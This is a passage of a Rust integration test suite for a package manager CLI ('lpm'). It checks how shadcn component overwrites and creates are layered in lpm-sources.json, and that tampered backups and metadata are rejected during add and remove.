        assert_eq!(
            st["packages"]["dead"]["files"][mp]["layer"].as_u64(),
            Some(1)
        );
        assert_eq!(st["packages"]["r0"]["files"][mp]["layer"].as_u64(), Some(2));
        assert_eq!(st["packages"]["r1"]["files"][mp]["layer"].as_u64(), Some(3));
        assert_eq!(st["packages"]["r2"]["files"][mp]["layer"].as_u64(), Some(4));
    }
    {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p.write_file(mp, "// A\n");
        let mut r0 = make_ow(&p, "r0", "// A\n", "// A\n", None);
        r0["files"][mp]["originalMode"] = json!(0o755);
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "r1": make_ow(&p, "r1", "// A\n", "// B\n", Some(1)),
                    "r2": make_ow(&p, "r2", "// B\n", "// A\n", Some(2)),
                    "r0": r0,
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(st["packages"]["r0"]["files"][mp]["layer"].as_u64(), Some(1));
        assert_eq!(st["packages"]["r1"]["files"][mp]["layer"].as_u64(), Some(2));
        assert_eq!(st["packages"]["r2"]["files"][mp]["layer"].as_u64(), Some(3));
    }

    // Part 8: Distinct-digest SCC scale guard (1,000 shadcn Creates + 1,000
    // Overwrites across a linear distinct-digest chain completes in O(V+E+N)).
    {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        let n = 1000usize;
        p.write_file(mp, &format!("// D-{n}\n"));
        let mut pkgs = serde_json::Map::new();
        for i in 0..n {
            let di = sha256_str(&format!("// D-{i}\n"));
            let dnext = sha256_str(&format!("// D-{}\n", i + 1));
            pkgs.insert(
                format!("@s/c-{i:04}"),
                json!({
                    "version": "sha256:1111",
                    "source": {
                        "kind": "shadcn",
                        "url": format!("https://example.com/r/c-{i}.json"),
                        "itemDigest": "sha256:1111",
                        "itemName": format!("c-{i}")
                    },
                    "files": {
                        mp: { "source": "ui/shared.tsx", "digest": di, "action": "create" }
                    }
                }),
            );
            pkgs.insert(
                format!("ow-{i:04}"),
                json!({
                    "version": "1.0.0",
                    "files": {
                        mp: {
                            "source": "shared.tsx",
                            "digest": dnext,
                            "action": "overwrite",
                            "originalDigest": di
                        }
                    }
                }),
            );
        }
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({ "schemaVersion": 3, "packages": pkgs }))
                .unwrap(),
        );
        let start = std::time::Instant::now();
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--dry-run",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let elapsed = start.elapsed();
        assert!(
            elapsed < std::time::Duration::from_secs(5),
            "2,000-record distinct-digest Create attachment took {elapsed:?} (expected O(V+E+N))"
        );
    }

    // Part 9: `lpm remove` validates tampered `Create` peer metadata before
    // `Overwrite -> Create` upgrades (layered & unlayered).
    for layered in [true, false] {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        p.write_file(mp, "// A\n");
        let layer = layered.then_some(1);
        let mut ow = make_ow(&p, "@t/ow", "// U\n", "// A\n", layer);
        ow["source"] = json!({
            "kind": "shadcn",
            "url": "https://example.com/r/ow.json",
            "itemDigest": "sha256:1111",
            "itemName": "ow"
        });
        let mut bad_cr = make_cr("// A\n", layer);
        bad_cr["files"][mp]["originalDigest"] = json!(sha256_str("// STRAY\n"));
        bad_cr["files"][mp]["originalMode"] = json!(0o77777);
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": if layered { 4 } else { 3 },
                "packages": { "@t/ow": ow, "@t/cr": bad_cr }
            }))
            .unwrap(),
        );
        let out = lpm(&p).args(["remove", "@t/ow"]).output().unwrap();
        assert!(
            !out.status.success(),
            "lpm remove must reject tampered Create peer metadata (layered={layered})"
        );
    }

    // Part 10 (case-insensitive fs): `transferred_match` case-only rename skip
    // validates out-of-graph co-owner backup in dry-run (parity with real run).
    let probe = TempProject::empty(r#"{"name":"probe","version":"1.0.0"}"#);
    probe.write_file("probe.txt", "1");
    if probe.path().join("PROBE.TXT").exists() {
        let old_files = std::sync::Arc::new(std::sync::Mutex::new(json!([
            { "path": "ui/shared.tsx", "type": "registry:ui", "content": "// A\n" }
        ])));
        let case_server = MockServer::start().await;
        {
            let f = old_files.clone();
            Mock::given(method("GET"))
                .and(path("/r/old.json"))
                .respond_with(move |_req: &wiremock::Request| {
                    ResponseTemplate::new(200).set_body_json(json!({
                        "name": "old",
                        "type": "registry:ui",
                        "files": f.lock().unwrap().clone()
                    }))
                })
                .mount(&case_server)
                .await;
        }
        Mock::given(method("GET"))
            .and(path("/r/co.json"))
            .respond_with(ResponseTemplate::new(200).set_body_json(json!({
                "name": "co",
                "type": "registry:ui",
                "files": [{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// A\n" }]
            })))
            .mount(&case_server)
            .await;
        Mock::given(method("GET"))
            .and(path("/r/adopter.json"))
            .respond_with(ResponseTemplate::new(200).set_body_json(json!({
                "name": "adopter",
                "type": "registry:ui",
                "files": [{ "path": "ui/Shared.tsx", "type": "registry:ui", "content": "// A\n" }]
            })))
            .mount(&case_server)
            .await;
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", case_server.uri()) }),
        );
        p.write_file(mp, "// USER\n");
        lpm(&p)
            .args([
                "add",
                "@t/co",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        lpm(&p)
            .args(["add", "@t/old", "--yes", "--no-install-deps", "--no-skills"])
            .assert()
            .success();
        p.write_file(&backup_rel("@t/co", mp), "// TAMPERED\n");
        *old_files.lock().unwrap() =
            json!([{ "path": "ui/other.tsx", "type": "registry:ui", "content": "// OTHER\n" }]);
        let dry = lpm(&p)
            .args([
                "add",
                "@t/old",
                "@t/adopter",
                "--dry-run",
                "--json",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .output()
            .unwrap();
        let real = lpm(&p)
            .args([
                "add",
                "@t/old",
                "@t/adopter",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .output()
            .unwrap();
        assert!(
            !dry.status.success(),
            "dry-run must reject tampered out-of-graph co-owner backup on transferred case-only rename skip"
        );
        assert!(!real.status.success());
    }
}

#[tokio::test]
async fn shadcn_backfill_prefix_priority_ranked_interior_split_dead_trails_buried_create_and_remove_mode_validation()
 {
    use sha2::{Digest, Sha256};

    let sha256_str = |s: &str| {
        let mut h = Sha256::new();
        h.update(s.as_bytes());
        format!("sha256-{}", hex::encode(h.finalize()))
    };
    let backup_rel = |pkg: &str, mp: &str| {
        let mut h = Sha256::new();
        h.update(pkg.as_bytes());
        h.update([0u8]);
        h.update(mp.as_bytes());
        format!(
            ".lpm/added-source-backups/{}.bak",
            hex::encode(h.finalize())
        )
    };
    let mp = "src/components/ui/shared.tsx";

    let shadcn_server = MockServer::start().await;
    Mock::given(method("GET"))
        .and(path("/r/top.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "top",
            "type": "registry:ui",
            "files": [{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// TOP\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    let make_ow = |p: &TempProject, pkg: &str, bak: &str, inst: &str, layer: Option<u64>| {
        p.write_file(&backup_rel(pkg, mp), bak);
        let mut entry = json!({
            "source": "shared.tsx",
            "digest": sha256_str(inst),
            "action": "overwrite",
            "originalDigest": sha256_str(bak),
        });
        if let Some(l) = layer {
            entry["layer"] = json!(l);
        }
        json!({ "version": "1.0.0", "files": { mp: entry } })
    };
    let make_cr = |inst: &str, layer: Option<u64>| {
        let mut entry = json!({
            "source": "shared.tsx",
            "digest": sha256_str(inst),
            "action": "create",
        });
        if let Some(l) = layer {
            entry["layer"] = json!(l);
        }
        json!({ "version": "1.0.0", "files": { mp: entry } })
    };

    // Part 1: Prefix priority when `pinned[0] > 1` (no strict_frontier theft).
    {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p.write_file(mp, "// D\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "a": make_ow(&p, "a", "// U\n", "// D\n", None),
                    "b": make_ow(&p, "b", "// D\n", "// X\n", None),
                    "p": make_ow(&p, "p", "// X\n", "// A\n", Some(3)),
                    "c": make_ow(&p, "c", "// A\n", "// D\n", None),
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(st["packages"]["a"]["files"][mp]["layer"].as_u64(), Some(1));
        assert_eq!(st["packages"]["b"]["files"][mp]["layer"].as_u64(), Some(2));
        assert_eq!(st["packages"]["p"]["files"][mp]["layer"].as_u64(), Some(3));
        assert_eq!(st["packages"]["c"]["files"][mp]["layer"].as_u64(), Some(4));
        for pkg in ["@t/top", "c", "p", "b", "a"] {
            lpm(&p).args(["remove", pkg]).assert().success();
        }
        assert_eq!(p.read_file(mp), "// U\n");
        assert!(!p.file_exists("lpm-sources.json"));
    }
    {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p.write_file(mp, "// U\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "a": make_ow(&p, "a", "// U\n", "// A\n", None),
                    "p": make_ow(&p, "p", "// A\n", "// B\n", Some(2)),
                    "b": make_ow(&p, "b", "// B\n", "// U\n", None),
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(st["packages"]["a"]["files"][mp]["layer"].as_u64(), Some(1));
        assert_eq!(st["packages"]["p"]["files"][mp]["layer"].as_u64(), Some(2));
        assert_eq!(st["packages"]["b"]["files"][mp]["layer"].as_u64(), Some(3));
    }

    // Part 2: Pass 4a prefix priority, ranked-BFS anti-backwards-chord, and consecutive seam skip.
    {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p.write_file(mp, "// D\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "a": make_cr("// A\n", None),
                    "b": make_ow(&p, "b", "// A\n", "// B\n", None),
                    "p": make_ow(&p, "p", "// B\n", "// A\n", Some(3)),
                    "x": make_ow(&p, "x", "// A\n", "// B\n", None),
                    "q": make_ow(&p, "q", "// B\n", "// D\n", Some(5)),
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(st["packages"]["a"]["files"][mp]["layer"].as_u64(), Some(1));
        assert_eq!(st["packages"]["p"]["files"][mp]["layer"].as_u64(), Some(3));
        assert_eq!(st["packages"]["q"]["files"][mp]["layer"].as_u64(), Some(5));
        let lb = st["packages"]["b"]["files"][mp]["layer"].as_u64().unwrap();
        let lx = st["packages"]["x"]["files"][mp]["layer"].as_u64().unwrap();
        assert!((lb == 2 && lx == 4) || (lx == 2 && lb == 4));
        let mid_ab = if lb == 4 { "b" } else { "x" };
        let pre_ab = if lb == 2 { "b" } else { "x" };
        for pkg in ["@t/top", "q", mid_ab, "p", pre_ab, "a"] {
            lpm(&p).args(["remove", pkg]).assert().success();
        }
        assert!(!p.file_exists(mp));
        assert!(!p.file_exists("lpm-sources.json"));
    }
    {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p.write_file(mp, "// X\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "p0": make_cr("// A\n", Some(1)),
                    "u1": make_ow(&p, "u1", "// A\n", "// X\n", None),
                    "u2": make_ow(&p, "u2", "// X\n", "// B\n", None),
                    "p1": make_ow(&p, "p1", "// B\n", "// C\n", Some(4)),
                    "u3": make_ow(&p, "u3", "// B\n", "// X\n", None),
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(st["packages"]["p0"]["files"][mp]["layer"].as_u64(), Some(1));
        assert_eq!(st["packages"]["u1"]["files"][mp]["layer"].as_u64(), Some(2));
        assert_eq!(st["packages"]["u2"]["files"][mp]["layer"].as_u64(), Some(3));
        assert_eq!(st["packages"]["p1"]["files"][mp]["layer"].as_u64(), Some(4));
        assert_eq!(st["packages"]["u3"]["files"][mp]["layer"].as_u64(), Some(5));
    }
    {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p.write_file(mp, "// A\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "p1": make_cr("// A\n", Some(1)),
                    "p2": make_ow(&p, "p2", "// A\n", "// B\n", Some(2)),
                    "p3": make_ow(&p, "p3", "// B\n", "// A\n", Some(3)),
                    "u1": make_ow(&p, "u1", "// A\n", "// C\n", None),
                    "u2": make_ow(&p, "u2", "// C\n", "// A\n", None),
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(st["packages"]["p1"]["files"][mp]["layer"].as_u64(), Some(1));
        assert_eq!(st["packages"]["p2"]["files"][mp]["layer"].as_u64(), Some(2));
        assert_eq!(st["packages"]["p3"]["files"][mp]["layer"].as_u64(), Some(3));
        assert_eq!(st["packages"]["u1"]["files"][mp]["layer"].as_u64(), Some(4));
        assert_eq!(st["packages"]["u2"]["files"][mp]["layer"].as_u64(), Some(5));
    }

    // Part 3: `allow_split_at_pref` splits at `first_reach` (multi-hop Create
    // prefix intact, and single-reach Create not split from its successor).
    {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p.write_file(mp, "// B\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 3,
                "packages": {
                    "g0": make_cr("// Z\n", None),
                    "u0": make_ow(&p, "u0", "// Z\n", "// B\n", None),
                    "x1": make_ow(&p, "x1", "// B\n", "// A\n", None),
                    "y1": make_ow(&p, "y1", "// B\n", "// C\n", None),
                    "y2": make_ow(&p, "y2", "// C\n", "// B\n", None),
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(st["packages"]["g0"]["files"][mp]["layer"].as_u64(), Some(1));
        assert_eq!(st["packages"]["u0"]["files"][mp]["layer"].as_u64(), Some(2));
        assert_eq!(st["packages"]["x1"]["files"][mp]["layer"].as_u64(), Some(3));
        assert_eq!(st["packages"]["y1"]["files"][mp]["layer"].as_u64(), Some(4));
        assert_eq!(st["packages"]["y2"]["files"][mp]["layer"].as_u64(), Some(5));
        for pkg in ["@t/top", "y2", "y1", "x1", "u0", "g0"] {
            lpm(&p).args(["remove", pkg]).assert().success();
        }
        assert!(!p.file_exists(mp));
        assert!(!p.file_exists("lpm-sources.json"));
    }
    {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p.write_file(mp, "// A\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 3,
                "packages": {
                    "p00": make_ow(&p, "p00", "// A\n", "// B\n", None),
                    "p01": make_cr("// B\n", None),
                    "p02": make_ow(&p, "p02", "// B\n", "// A\n", None),
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(
            st["packages"]["p00"]["files"][mp]["layer"].as_u64(),
            Some(1)
        );
        assert_eq!(
            st["packages"]["p01"]["files"][mp]["layer"].as_u64(),
            Some(2)
        );
        assert_eq!(
            st["packages"]["p02"]["files"][mp]["layer"].as_u64(),
            Some(3)
        );
        for pkg in ["@t/top", "p02", "p01", "p00"] {
            lpm(&p).args(["remove", pkg]).assert().success();
        }
        assert_eq!(p.read_file(mp), "// A\n");
        assert!(!p.file_exists("lpm-sources.json"));
    }

    // Part 4: Live `Create` consumes reachable dead branches before live sink trail.
    {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p.write_file(mp, "// C\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 3,
                "packages": {
                    "a": make_cr("// B\n", None),
                    "b": make_ow(&p, "b", "// B\n", "// C\n", None),
                    "c": make_ow(&p, "c", "// B\n", "// D\n", None),
                    "d": make_ow(&p, "d", "// D\n", "// B\n", None),
                    "e": make_ow(&p, "e", "// D\n", "// E\n", None),
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(st["packages"]["a"]["files"][mp]["layer"].as_u64(), Some(1));
        assert_eq!(st["packages"]["c"]["files"][mp]["layer"].as_u64(), Some(2));
        assert_eq!(st["packages"]["e"]["files"][mp]["layer"].as_u64(), Some(3));
        assert_eq!(st["packages"]["d"]["files"][mp]["layer"].as_u64(), Some(4));
        assert_eq!(st["packages"]["b"]["files"][mp]["layer"].as_u64(), Some(5));
        for pkg in ["@t/top", "b", "d", "e", "c", "a"] {
            lpm(&p).args(["remove", pkg]).assert().success();
        }
        assert!(!p.file_exists(mp));
        assert!(!p.file_exists("lpm-sources.json"));
    }
    {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p.write_file(mp, "// C\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 3,
                "packages": {
                    "g0": make_cr("// Z\n", None),
                    "z_dead": make_ow(&p, "z_dead", "// Z\n", "// W\n", None),
                    "g1": make_ow(&p, "g1", "// Z\n", "// B\n", None),
                    "x1": make_ow(&p, "x1", "// B\n", "// A\n", None),
                    "y2": make_ow(&p, "y2", "// B\n", "// C\n", None),
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(st["packages"]["g0"]["files"][mp]["layer"].as_u64(), Some(1));
        assert_eq!(
            st["packages"]["z_dead"]["files"][mp]["layer"].as_u64(),
            Some(2)
        );
        assert_eq!(st["packages"]["g1"]["files"][mp]["layer"].as_u64(), Some(3));
        assert_eq!(st["packages"]["x1"]["files"][mp]["layer"].as_u64(), Some(4));
        assert_eq!(st["packages"]["y2"]["files"][mp]["layer"].as_u64(), Some(5));
        for pkg in ["@t/top", "y2", "x1", "g1", "z_dead", "g0"] {
            lpm(&p).args(["remove", pkg]).assert().success();
        }
        assert!(!p.file_exists(mp));
        assert!(!p.file_exists("lpm-sources.json"));
    }

    // Part 5: Buried-layer guard on live `Create(disk_digest)` (interior bridge,
    // manual-edit gap, and buried pinned overwrite with live unlayered producer).
    {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p.write_file(mp, "// A\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "a": make_cr("// A\n", Some(1)),
                    "b": make_ow(&p, "b", "// A\n", "// B\n", Some(2)),
                    "x": make_ow(&p, "x", "// B\n", "// A\n", None),
                    "y": make_ow(&p, "y", "// A\n", "// C\n", Some(4)),
                    "z": make_cr("// A\n", None),
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(
            st["packages"]["@t/top"]["files"][mp]["layer"].as_u64(),
            Some(6)
        );
        for pkg in ["a", "b", "x", "y", "z"] {
            assert!(st["packages"][pkg]["files"][mp]["layer"].as_u64().is_some());
        }
    }
    {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p.write_file(mp, "// A\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "p1": make_cr("// A\n", Some(1)),
                    "p2": make_ow(&p, "p2", "// M\n", "// C\n", Some(2)),
                    "p3": make_cr("// A\n", None),
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(st["packages"]["p2"]["files"][mp]["layer"].as_u64(), Some(1));
        assert_eq!(st["packages"]["p1"]["files"][mp]["layer"].as_u64(), Some(2));
        assert_eq!(st["packages"]["p3"]["files"][mp]["layer"].as_u64(), Some(2));
    }
    {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p.write_file(mp, "// A\n");
        let mut s_u2 = make_cr("// A\n", None);
        s_u2["source"] = json!({
            "kind": "shadcn",
            "url": "https://example.com/r/u2.json",
            "itemDigest": "sha256:1111",
            "itemName": "u2"
        });
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "p1": make_cr("// X\n", Some(1)),
                    "p2": make_ow(&p, "p2", "// X\n", "// A\n", Some(2)),
                    "p3": make_ow(&p, "p3", "// A\n", "// B\n", Some(3)),
                    "u1": make_ow(&p, "u1", "// X\n", "// A\n", None),
                    "@s/u2": s_u2,
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(
            st["packages"]["@s/u2"]["files"][mp]["layer"].as_u64(),
            Some(4)
        );
    }

    // Part 6: Non-default `originalMode` self-loop splices at layer 1 before `pinned[0]@2`.
    {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p.write_file(mp, "// A\n");
        let mut a = make_ow(&p, "a", "// A\n", "// A\n", None);
        a["files"][mp]["originalMode"] = json!(0o600);
        let mut b = make_ow(&p, "b", "// A\n", "// B\n", Some(2));
        b["files"][mp]["originalMode"] = json!(0o644);
        let mut c = make_ow(&p, "c", "// B\n", "// A\n", Some(3));
        c["files"][mp]["originalMode"] = json!(0o644);
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": { "a": a, "b": b, "c": c }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(st["packages"]["a"]["files"][mp]["layer"].as_u64(), Some(1));
        assert_eq!(st["packages"]["b"]["files"][mp]["layer"].as_u64(), Some(2));
        assert_eq!(st["packages"]["c"]["files"][mp]["layer"].as_u64(), Some(3));
    }

    // Part 7: Linear scale guard on 2,000 pinned + 2,000 unlayered records.
    {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        let half = 2000usize;
        p.write_file(mp, &format!("// D-{}\n", half * 2));
        let mut pkgs = serde_json::Map::new();
        for i in 0..(half * 2) {
            let di = sha256_str(&format!("// D-{i}\n"));
            let dnext = sha256_str(&format!("// D-{}\n", i + 1));
            let mut f = json!({
                "source": "shared.tsx",
                "digest": dnext,
                "action": "overwrite",
                "originalDigest": di,
            });
            if i < half {
                f["layer"] = json!((i + 1) as u64);
            }
            pkgs.insert(
                format!("p-{i:04}"),
                json!({ "version": "1.0.0", "files": { mp: f } }),
            );
        }
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({ "schemaVersion": 4, "packages": pkgs }))
                .unwrap(),
        );
        let start = std::time::Instant::now();
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--dry-run",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let elapsed = start.elapsed();
        assert!(
            elapsed < std::time::Duration::from_secs(5),
            "4,000-record mixed pinned+unlayered backfill took {elapsed:?} (expected linear)"
        );
    }

    // Part 8: `lpm remove` validates peers before mutating `originalMode` even
    // when the retiring top owner's backup is Elsewhere.
    {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        p.write_file(mp, "// U\n");
        let p1 = make_ow(&p, "p1", "// U\n", "// A\n", Some(1));
        p.write_file(&backup_rel("p1", mp), "// TAMPERED\n");
        let p2 = json!({
            "version": "1.0.0",
            "files": {
                mp: {
                    "source": "shared.tsx",
                    "digest": sha256_str("// B\n"),
                    "action": "overwrite",
                    "originalDigest": sha256_str("// U\n"),
                    "originalMode": 0o755,
                    "layer": 2
                }
            }
        });
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": { "p1": p1, "p2": p2 }
            }))
            .unwrap(),
        );
        let out = lpm(&p).args(["remove", "p2"]).output().unwrap();
        assert!(
            !out.status.success(),
            "lpm remove must reject tampered peer before propagating originalMode from Elsewhere top owner"
        );
    }

    // Part 9 (case-insensitive fs): Unmanaged `transferred_match` case-only
    // rename skip rejects tampered out-of-graph co-owner in BOTH dry-run and real run.
    let probe = TempProject::empty(r#"{"name":"probe","version":"1.0.0"}"#);
    probe.write_file("probe.txt", "1");
    if probe.path().join("PROBE.TXT").exists() {
        let case_server = MockServer::start().await;
        Mock::given(method("GET"))
            .and(path("/r/old.json"))
            .respond_with(ResponseTemplate::new(200).set_body_json(json!({
                "name": "old",
                "type": "registry:ui",
                "files": [{ "path": "ui/other.tsx", "type": "registry:ui", "content": "// OTHER\n" }]
            })))
            .mount(&case_server)
            .await;
        Mock::given(method("GET"))
            .and(path("/r/adopter.json"))
            .respond_with(ResponseTemplate::new(200).set_body_json(json!({
                "name": "adopter",
                "type": "registry:ui",
